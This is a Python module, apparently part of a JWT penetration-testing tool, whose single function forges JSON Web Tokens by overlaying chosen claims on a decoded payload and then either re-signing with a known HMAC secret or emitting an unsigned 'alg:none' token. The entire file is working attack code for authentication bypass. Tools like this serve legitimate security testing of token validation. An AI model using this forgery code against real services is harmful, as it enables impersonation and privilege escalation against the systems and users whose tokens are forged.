import hashlib
import hmac
import json
from typing import Any

from .utils import decode_token, b64url_encode

_HMAC_DIGESTS = {
    'HS256': hashlib.sha256,
    'HS384': hashlib.sha384,
    'HS512': hashlib.sha512,
}


def forge_token(
    token: str,
    new_claims: dict[str, Any],
    secret: str = '',
    alg: str | None = None,
) -> str:
    """
    Forge a JWT by overlaying new_claims onto the existing payload, then re-signing.

    - For HS256/384/512: provide the known secret.
    - For alg:none (or when secret is empty): produces an unsigned token.
    - Use alg='none' to explicitly force unsigned output.

    Existing claims not in new_claims are preserved.
    """
    header, payload, _ = decode_token(token)

    if alg is not None:
        header['alg'] = alg

    payload.update(new_claims)

    new_header_b64 = b64url_encode(json.dumps(header, separators=(',', ':')).encode())
    new_payload_b64 = b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
    signing_input = f"{new_header_b64}.{new_payload_b64}"

    effective_alg = header.get('alg', '').upper()

    if effective_alg == 'NONE' or not secret:
        return f"{signing_input}."

    digest = _HMAC_DIGESTS.get(effective_alg)
    if digest is None:
        raise ValueError(
            f"Cannot re-sign with alg={header['alg']!r} - only HS256/384/512 supported. "
            "Use --alg none to produce an unsigned token."
        )

    sig = hmac.new(secret.encode(), signing_input.encode(), digest).digest()
    return f"{signing_input}.{b64url_encode(sig)}"
